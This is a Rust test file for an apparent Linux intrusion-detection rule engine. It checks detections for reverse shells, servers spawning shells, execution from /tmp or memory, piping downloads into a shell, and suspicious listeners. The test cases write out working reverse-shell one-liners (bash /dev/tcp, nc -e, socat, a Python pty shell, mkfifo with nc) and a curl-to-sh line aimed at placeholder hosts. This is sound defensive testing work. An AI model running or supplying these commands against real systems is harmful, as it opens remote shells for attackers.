// SPDX-License-Identifier: Apache-2.0
//! The phase 1A behaviour rules, now written in the rule language.
mod common;
use common::*;
use vigil_core::rules::config::path_matches;

#[test]
fn server_spawns_shell_tier1_is_critical_with_freeze_and_kill() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let cg = w.service_cg;
    let f = exec(&mut w, 11, 10, "/usr/bin/sh", &["sh", "-c", "id"], cg);
    let r = rule(&f, "server_spawns_shell").expect("finding");
    assert_eq!(r.severity, Severity::Critical);
    assert_eq!(actions(r), vec![ActionKind::FreezeProcess, ActionKind::KillProcessTree]);
    assert_eq!(r.subject, k(11));
    assert!(matches!(&r.proposals[0].target, Target::Processes(v) if v.contains(&k(11))));
}

#[test]
fn server_spawns_shell_tier2_alone_only_notifies() {
    let mut w = World::new(Profile::Server);
    snap(&mut w, 10, 1, "/usr/sbin/php-fpm8.2", &["php-fpm: pool www"], USER_CG);
    let f = exec(&mut w, 11, 10, "/bin/sh", &["sh", "-c", "convert x"], USER_CG);
    assert!(rule(&f, "server_spawns_shell").is_none());
    let r = rule(&f, "app_server_spawns_shell").expect("finding");
    assert_eq!(r.severity, Severity::Medium);
    assert_eq!(actions(r), vec![ActionKind::Notify]);
    assert!(r.second_signal);
}

#[test]
fn comm_lookalike_is_not_a_server() {
    let mut w = World::new(Profile::Server);
    snap(&mut w, 10, 1, "/usr/bin/python3", &["nginx"], USER_CG); // comm is "nginx" in ev()
    assert!(exec(&mut w, 11, 10, "/bin/sh", &["sh"], USER_CG).is_empty());
}

#[test]
fn shell_four_hops_below_server_is_ignored() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    snap(&mut w, 11, 10, "/usr/bin/a", &["a"], USER_CG);
    snap(&mut w, 12, 11, "/usr/bin/b", &["b"], USER_CG);
    snap(&mut w, 13, 12, "/usr/bin/c", &["c"], USER_CG);
    assert!(rule(&exec(&mut w, 14, 13, "/bin/sh", &["sh"], USER_CG), "server_spawns_shell").is_none());
}

#[test]
fn reverse_shell_args_fire() {
    let cases: &[(&str, &[&str])] = &[
        ("/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"]),
        ("/usr/bin/bash", &["bash", "-c", "set -- /dev/tcp/1.2.3.4/44; sh -i >& $1"]),
        ("/usr/bin/bash", &["bash", "-c", "for h in /dev/tcp/1.2.3.4/44; do exec 3<> $h; done"]),
        ("/usr/bin/nc", &["nc", "-e", "/bin/sh", "1.2.3.4", "1"]),
        ("/usr/bin/socat", &["socat", "exec:/bin/sh", "tcp:1.2.3.4:1"]),
        ("/usr/bin/python3.11", &["python3", "-c", "import socket,os,pty;s=socket.socket();s.connect((\"1.2.3.4\",1));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"sh\")"]),
    ];
    for (i, (path, argv)) in cases.iter().enumerate() {
        let mut w = World::new(Profile::Desktop);
        terminal(&mut w);
        let f = exec(&mut w, 30 + i as u32, 21, path, argv, USER_CG);
        let r = rule(&f, "reverse_shell_args").unwrap_or_else(|| panic!("{argv:?}"));
        assert_eq!(r.severity, Severity::Critical);
        assert_eq!(actions(r), vec![ActionKind::FreezeProcess, ActionKind::KillProcessTree]);
    }
}

#[test]
fn reverse_shell_lookalikes_do_not_fire() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    assert!(exec(&mut w, 30, 21, "/usr/bin/bash", &["bash", "-c", "echo /dev/tcpdump"], USER_CG).is_empty());
    assert!(exec(&mut w, 31, 21, "/usr/bin/nc", &["nc", "-z", "host", "22"], USER_CG).is_empty());
    assert!(exec(&mut w, 32, 21, "/usr/bin/pgrep", &["pgrep", "-f", "/dev/tcp/127.0.0.1/4444"], USER_CG).is_empty(), "only shells interpret /dev/tcp/");
}

/// Container health checks and "wait for the port" loops talk to the machine
/// itself; that alone is no reverse shell. What the connection says must not
/// reach a shell, though: an ssh tunnel ends on 127.0.0.1 too.
#[test]
fn a_check_of_a_local_port_is_not_a_reverse_shell() {
    let fires = |cmd: &str, service: bool| {
        let mut w = World::new(if service { Profile::Server } else { Profile::Desktop });
        terminal(&mut w);
        let cg = if service { w.service_cg } else { USER_CG };
        rule(&exec(&mut w, 50, 21, "/usr/bin/bash", &["bash", "-c", cmd], cg), "reverse_shell_args").is_some()
    };
    for cmd in [
        "exec 3<>/dev/tcp/127.0.0.1/9000; echo -e 'GET /health HTTP/1.1\\r\\n\\r\\n' >&3; cat <&3 | grep -q UP",
        "</dev/tcp/localhost/8080",
        "until printf '' 2>>/dev/null >>/dev/tcp/localhost/5432; do sleep 1; done",
        "timeout 1 bash -c ':> /dev/tcp/127.0.0.1/5432' || exit 1",
        "(echo > /dev/tcp/::1/80) >/dev/null 2>&1",
        "p=/dev/tcp/127.0.0.1/80; : > $p",
    ] {
        assert!(!fires(cmd, false), "session: {cmd}");
        assert!(!fires(cmd, true), "service: {cmd}");
    }
    for cmd in [
        "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
        "exec 5<>/dev/tcp/localhost/4444; cat <&5 | while read l; do $l 2>&5 >&5; done",
        "0<&196;exec 196<>/dev/tcp/127.0.0.1/44; sh <&196 >&196 2>&196",
        "cat </dev/tcp/127.0.0.1/44 | sh",
        "exec 3<>/dev/tcp/127.0.0.1/44; eval \"$(cat <&3)\"",
        "exec 3<>/dev/tcp/127.0.0.1/44; . /dev/fd/3",
        "exec 3<>/dev/tcp/127.0.0.1/44; bash /dev/fd/3",
        "exec 3<>/dev/tcp/127.0.0.1/44; bash -s x <&3",
        "exec 3<>/dev/tcp/127.0.0.1/44; xargs -I{} sh -c {} <&3",
        ": >/dev/tcp/127.0.0.1/80; exec 3<>/dev/tcp/1.2.3.4/44",
        "exec 3<>/dev/tcp/127.0.0.1.example.com/44",
        "exec 3<>/dev/tcp/localhost.example.com/44",
        "exec 3<>/dev/tcp/128.0.0.1/44",
        "exec 3<>/dev/tcp/12.7.0.1/44",
        "exec 3<>/dev/tcp/$H/44",
        "exec 3<>/dev/tcp/example.com/44",
        "exec 3<>/dev/tcp/2001:db8::1/44",
    ] {
        assert!(fires(cmd, false), "session: {cmd}");
        assert!(fires(cmd, true), "service: {cmd}");
    }
}

#[test]
fn text_about_reverse_shells_is_not_a_reverse_shell() {
    // Host, 2026-12-18: a here-document in a session was reported critical.
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    for (i, cmd) in [
        "cat > notes.md <<'EOF'\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\nEOF\ngit add notes.md",
        "git commit -m 'detect mkfifo /tmp/f; nc 1.2.3.4 1 | sh and /dev/tcp/1.2.3.4/4444'",
        "cat >> doc.md <<'EOF'\nmkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 1.2.3.4 4444 > /tmp/f\nnc 1.2.3.4 1 | sh\nEOF",
    ]
    .iter()
    .enumerate()
    {
        let f = exec(&mut w, 40 + i as u32, 21, "/usr/bin/zsh", &["zsh", "-c", cmd], USER_CG);
        assert!(f.is_empty(), "{cmd}: {:?}", f.iter().map(|x| x.rule_id).collect::<Vec<_>>());
    }
    // The same text run by a shell, or anywhere below a server, counts.
    let run = "echo 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1' | bash";
    assert!(rule(&exec(&mut w, 50, 21, "/usr/bin/zsh", &["zsh", "-c", run], USER_CG), "reverse_shell_args").is_some());
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let cg = w.service_cg;
    let drop = "echo 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1' > /tmp/x.sh";
    assert!(rule(&exec(&mut w, 11, 10, "/bin/sh", &["sh", "-c", drop], cg), "reverse_shell_args").is_some());
}

#[test]
fn exec_from_tmp_by_service() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let cg = w.service_cg;
    let img = image("/tmp/x", 77);
    let file = img.file.clone();
    let f = exec_img(&mut w, 11, 10, img, &["./x"], cg);
    let r = rule(&f, "exec_from_tmp_by_service").expect("finding");
    assert_eq!(r.severity, Severity::High);
    // Servers also quarantine the file (phase 2G); desktops do not.
    assert_eq!(actions(r), vec![ActionKind::FreezeProcess, ActionKind::DenyExec, ActionKind::QuarantineFile]);
    assert_eq!(r.proposals[1].target, Target::File(file.clone()));
    assert_eq!(r.proposals[2].target, Target::File(file.clone()));
    assert!(r.files.contains(&file));
    let mut w = World::new(Profile::Desktop);
    nginx(&mut w);
    let cg = w.service_cg;
    let f = exec_img(&mut w, 11, 10, image("/tmp/x", 77), &["./x"], cg);
    assert_eq!(actions(rule(&f, "exec_from_tmp_by_service").unwrap()), vec![ActionKind::FreezeProcess, ActionKind::DenyExec]);
}

#[test]
fn exec_from_tmp_in_a_service_cgroup_without_server_fires() {
    let mut w = World::new(Profile::Server);
    let cg = w.service_cg;
    snap(&mut w, 40, 1, "/usr/bin/backup-tool", &["backup-tool"], cg);
    assert!(rule(&exec(&mut w, 41, 40, "/var/tmp/y", &["y"], cg), "exec_from_tmp_by_service").is_some());
}

#[test]
fn exec_from_tmp_in_terminal_is_ignored() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    assert!(exec(&mut w, 30, 21, "/tmp/x", &["./x"], USER_CG).is_empty());
}

#[test]
fn memfd_exec_fires_unless_runtime() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    let mut img = image("/", 5);
    img.flags = FileFlags { unlinked: true, memfd: true, other_mnt_ns: false, sandbox: false };
    let all = exec_img(&mut w, 30, 21, img.clone(), &["x"], USER_CG);
    let r = rule(&all, "memfd_exec").expect("finding");
    assert_eq!(r.severity, Severity::Critical);
    assert!(rule(&all, "deleted_binary_exec").is_none(), "a memfd is not also reported as a deleted binary");

    snap_as(&mut w, 50, 1, image("/usr/bin/runc", 50), &["runc", "init"], USER_CG, 0);
    assert!(exec_img(&mut w, 50, 1, img.clone(), &["runc", "init"], USER_CG).is_empty());

    // A user's runc (LD_PRELOAD, ptrace) earns no exemption.
    snap_as(&mut w, 51, 1, image("/usr/bin/runc", 51), &["runc"], USER_CG, 1000);
    assert!(rule(&exec_img(&mut w, 51, 1, img, &["x"], USER_CG), "memfd_exec").is_some());
}

#[test]
fn download_pipe_shell_in_service_only() {
    let mut w = World::new(Profile::Server);
    let cg = w.service_cg;
    snap(&mut w, 40, 1, "/usr/bin/cron-job", &["job"], cg);
    let f = exec(&mut w, 41, 40, "/bin/sh", &["sh", "-c", "curl -s http://x | sh"], cg);
    let r = rule(&f, "download_pipe_shell").expect("finding");
    assert_eq!(r.severity, Severity::High);
    assert_eq!(actions(r), vec![ActionKind::FreezeProcess]);

    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    assert!(exec(&mut w, 30, 21, "/bin/sh", &["sh", "-c", "curl -s http://x | sh"], USER_CG).is_empty());
}

#[test]
fn deleted_binary_exec_fires_unless_package_manager() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    let mut img = image("/tmp/del", 9);
    img.flags.unlinked = true;
    let f = exec_img(&mut w, 30, 21, img.clone(), &["del"], USER_CG);
    assert_eq!(rule(&f, "deleted_binary_exec").expect("finding").severity, Severity::High);

    snap_as(&mut w, 60, 1, image("/usr/bin/pacman", 60), &["pacman", "-Syu"], USER_CG, 0);
    assert!(exec_img(&mut w, 61, 60, img.clone(), &["x"], USER_CG).is_empty());

    snap_as(&mut w, 62, 1, image("/usr/bin/pacman", 62), &["pacman", "-V"], USER_CG, 1000);
    assert!(rule(&exec_img(&mut w, 63, 62, img, &["x"], USER_CG), "deleted_binary_exec").is_some(), "a user's pacman earns no exemption");
}

#[test]
fn shell_connects_out() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    snap(&mut w, 11, 10, "/usr/bin/bash", &["bash"], USER_CG);
    let f = net(&mut w, 11, false, "203.0.113.7", 4444);
    let r = rule(&f, "shell_connects_out").expect("finding");
    // Servers also block the remote end (phase 2D: one hour, protected
    // addresses never); desktops only freeze.
    assert_eq!(actions(r), vec![ActionKind::FreezeProcess, ActionKind::BlockAddr]);
    assert!(net(&mut w, 11, false, "127.0.0.1", 80).is_empty());
    assert!(net(&mut w, 11, false, "10.0.0.1", 80).is_empty());
    assert!(net(&mut w, 11, false, "fd00::1", 80).is_empty());

    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    assert!(net(&mut w, 21, false, "203.0.113.7", 443).is_empty());
}

#[test]
fn listener_from_tmp() {
    let mut w = World::new(Profile::Desktop);
    snap(&mut w, 70, 1, "/dev/shm/x", &["x"], USER_CG);
    let f = net(&mut w, 70, true, "0.0.0.0", 4444);
    let r = rule(&f, "listener_from_tmp").expect("finding");
    assert_eq!(actions(r), vec![ActionKind::DenyBind, ActionKind::FreezeProcess]);
    assert_eq!(r.proposals[0].target, Target::Port(Proto::Tcp, 4444));
    assert!(r.ports.contains(&(Proto::Tcp, 4444)));

    snap(&mut w, 71, 1, "/home/u/proj/target/debug/app", &["app"], USER_CG);
    assert!(net(&mut w, 71, true, "0.0.0.0", 8080).is_empty(), "desktop never matches home directories");

    let mut w = World::new(Profile::Server);
    snap(&mut w, 71, 1, "/home/u/app", &["app"], USER_CG);
    assert!(rule(&net(&mut w, 71, true, "0.0.0.0", 8080), "listener_from_tmp").is_some());
    assert!(net(&mut w, 71, true, "127.0.0.1", 8081).is_empty());
}

#[test]
fn busybox_applet_selects_shell() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    assert!(rule(&exec(&mut w, 11, 10, "/bin/busybox", &["sh", "-c", "id"], USER_CG), "server_spawns_shell").is_some());
    assert!(exec(&mut w, 12, 10, "/bin/busybox", &["ls", "/"], USER_CG).is_empty());
    // Named as an argument, and its script.
    let f = exec(&mut w, 13, 10, "/bin/busybox", &["busybox", "sh", "-c", "sh -i >& /dev/tcp/1.2.3.4/44"], USER_CG);
    assert!(rule(&f, "server_spawns_shell").is_some());
    snap(&mut w, 14, 1, "/usr/bin/cat", &["cat"], USER_CG);
    let f = exec(&mut w, 15, 14, "/bin/busybox", &["/bin/busybox", "ash", "-c", "sh -i >& /dev/tcp/1.2.3.4/44"], USER_CG);
    assert!(rule(&f, "reverse_shell_args").is_some());
    assert!(exec(&mut w, 16, 10, "/bin/busybox", &["busybox", "ls", "sh"], USER_CG).is_empty());
}

#[test]
fn denied_exec_is_ignored() {
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let e = ev(k(11), USER_CG, EventKind::Exec(ExecEvent {
        filename: "/bin/sh".into(),
        image: image("/bin/sh", 3),
        interpreter: None,
        argv: vec!["sh".into()],
        argv_truncated: false,
        parent: k(10),
        verdict: Verdict::Denied,
            stdin: Default::default(), stdout: Default::default(),
        }));
    assert!(w.run(e).is_empty());
}

#[test]
fn default_config_parses() {
    let c = RuleSet::default();
    assert!(c.list("shells").unwrap().iter().any(|s| s == "/bin/sh"));
    assert!(c.list("tier1_servers").unwrap().iter().any(|s| s == "/usr/sbin/nginx"));
    let file = std::fs::read_to_string(concat!(env!("CARGO_MANIFEST_DIR"), "/../../packaging/etc/rules.toml")).unwrap();
    assert_eq!(RuleSet::compile(&[("rules.toml".into(), file)]).unwrap().rules().len(), c.rules().len());
}

#[test]
fn glob_patterns() {
    assert!(path_matches("/usr/lib/jvm/*/bin/java", "/usr/lib/jvm/java-17-openjdk/bin/java"));
    assert!(path_matches("/usr/sbin/php-fpm*", "/usr/sbin/php-fpm8.2"));
    assert!(path_matches("/bin/sh", "/bin/sh"));
    assert!(!path_matches("/usr/bin/*", "/usr/bin/x/y"), "* does not cross /");
    assert!(!path_matches("/bin/sh", "/bin/shx"));
}

#[test]
fn reexec_of_own_deleted_binary_is_not_a_finding() {
    // Browsers re-exec /proc/self/exe; after an upgrade that file is unlinked.
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    let chrome = image("/opt/google/chrome/chrome", 4242);
    snap_as(&mut w, 80, 21, chrome.clone(), &["chrome"], USER_CG, 1000);
    let mut after = chrome;
    after.flags.unlinked = true;
    w.run(ev(k(80), USER_CG, EventKind::Fork(ForkEvent { child: k(81), shares: false })));
    assert!(exec_img(&mut w, 81, 80, after, &["chrome", "--type=gpu-process"], USER_CG).is_empty());
}

#[test]
fn netcat_patterns_are_exact() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    assert!(exec(&mut w, 30, 21, "/usr/bin/ncdu", &["ncdu", "-e"], USER_CG).is_empty());
    assert!(exec(&mut w, 31, 21, "/usr/bin/ncal", &["ncal", "-e"], USER_CG).is_empty());
    assert!(rule(&exec(&mut w, 32, 21, "/usr/bin/nc.openbsd", &["nc", "-e", "/bin/sh", "x", "1"], USER_CG), "reverse_shell_args").is_some());
}

#[test]
fn node_is_not_a_server_on_the_desktop() {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    snap(&mut w, 30, 21, "/usr/bin/node", &["node", "npm-cli.js", "run", "build"], USER_CG);
    assert!(exec(&mut w, 31, 30, "/bin/sh", &["sh", "-c", "webpack"], USER_CG).is_empty());
    assert!(exec(&mut w, 32, 30, "/tmp/x", &["x"], USER_CG).is_empty());
    let mut w = World::new(Profile::Server);
    snap(&mut w, 30, 1, "/usr/bin/node", &["node", "server.js"], USER_CG);
    assert!(rule(&exec(&mut w, 31, 30, "/bin/sh", &["sh"], USER_CG), "app_server_spawns_shell").is_some());
}

#[test]
fn listener_rules_spare_ephemeral_loopback_and_tool_dirs() {
    let mut w = World::new(Profile::Desktop);
    snap(&mut w, 70, 1, "/dev/shm/x", &["x"], USER_CG);
    assert!(net(&mut w, 70, true, "0.0.0.0", 0).is_empty(), "port 0 is ephemeral and must never be denied");
    assert!(net(&mut w, 70, true, "127.0.0.1", 4444).is_empty(), "desktop loopback listeners are local tools");
    assert!(rule(&net(&mut w, 70, true, "0.0.0.0", 4444), "listener_from_tmp").is_some(), "a public bind shell still fires");
    snap(&mut w, 71, 1, "/tmp/go-build1234/b001/server.test", &["server.test"], USER_CG);
    assert!(net(&mut w, 71, true, "0.0.0.0", 8080).is_empty());
    snap(&mut w, 72, 1, "/tmp/.mount_AppXyz/usr/bin/app", &["app"], USER_CG);
    assert!(net(&mut w, 72, true, "0.0.0.0", 8081).is_empty());
}

#[test]
fn foreign_mount_namespace_paths_earn_no_deny_and_no_trust() {
    // An unprivileged user bind-mounts /usr/bin/bash over /tmp/x in a private
    // mount namespace: the payload is frozen, but bash's inode is not denied.
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    let cg = w.service_cg;
    let f = exec_img(&mut w, 11, 10, foreign(image("/tmp/x", 77)), &["/tmp/x"], cg);
    let r = rule(&f, "exec_from_tmp_by_service").expect("still a finding");
    assert_eq!(actions(r), vec![ActionKind::FreezeProcess]);
    assert!(r.files.is_empty());

    // A fake "kitty" from a private namespace is not a terminal.
    let mut w = World::new(Profile::Desktop);
    snap(&mut w, 1, 0, "/usr/lib/systemd/systemd", &["/sbin/init"], USER_CG);
    snap_as(&mut w, 20, 1, foreign(image("/usr/bin/kitty", 20)), &["kitty"], USER_CG, 1000);
    snap(&mut w, 21, 20, "/usr/bin/bash", &["bash"], USER_CG);
    assert!(rule(&net(&mut w, 21, false, "203.0.113.7", 443), "shell_connects_out").is_some());
}

#[test]
fn a_notify_only_rule_proposes_only_notify() {
    use vigil_core::rules::dsl::check::{RuleSet, DEFAULT_RULES_TOML};
    let set = RuleSet::compile(&[
        ("rules.toml".into(), DEFAULT_RULES_TOML.into()),
        ("90-gui.toml".into(), "notify_only = [\"server_spawns_shell\"]".into()),
    ])
    .unwrap();
    let mut w = World::with_rules(Profile::Server, set);
    nginx(&mut w);
    let cg = w.service_cg;
    let f = exec(&mut w, 11, 10, "/usr/bin/sh", &["sh", "-c", "id"], cg);
    let r = rule(&f, "server_spawns_shell").expect("finding");
    assert_eq!(r.severity, Severity::Critical, "the case keeps its severity");
    assert_eq!(actions(r), vec![ActionKind::Notify]);
}

#[test]
fn a_container_package_managers_scripts_from_memory_only_notify() {
    // Alpine's apk 3 runs install scripts from a memfd: every `podman build`
    // with `apk add` was killed (soak of 2026-12-22).
    let mut w = World::new(Profile::Desktop);
    let mem = || {
        let mut i = image("/", 900);
        i.flags = FileFlags { unlinked: true, memfd: true, other_mnt_ns: true, sandbox: false };
        i
    };
    let mut run = |pid: u32, interp: Option<&str>, argv: &[&str]| {
        w.run(ev(k(1), USER_CG, EventKind::Fork(ForkEvent { child: k(pid), shares: false })));
        let f = w.run(ev(k(pid), USER_CG, EventKind::Exec(ExecEvent {
            filename: "/proc/self/fd/11".into(),
            image: mem(),
            interpreter: interp.map(|p| foreign(image(p, 901))),
            argv: argv.iter().map(|s| s.to_string()).collect(),
            argv_truncated: false,
            parent: k(1),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })));
        (rule(&f, "memfd_exec").is_some(), rule(&f, "memfd_script_in_container").map(actions))
    };
    assert_eq!(run(60, Some("/bin/busybox"), &["/bin/busybox", "sh", "/proc/self/fd/11", "/usr/bin"]), (false, Some(vec![ActionKind::Notify])));
    assert_eq!(run(61, Some("/bin/sh"), &["/bin/sh", "/proc/self/fd/11"]), (false, Some(vec![ActionKind::Notify])));
    assert_eq!(run(62, Some("/usr/bin/python3"), &["/usr/bin/python3", "/proc/self/fd/11"]), (true, None));
    assert_eq!(run(63, None, &["sh"]), (true, None), "a program, whatever it calls itself");
}
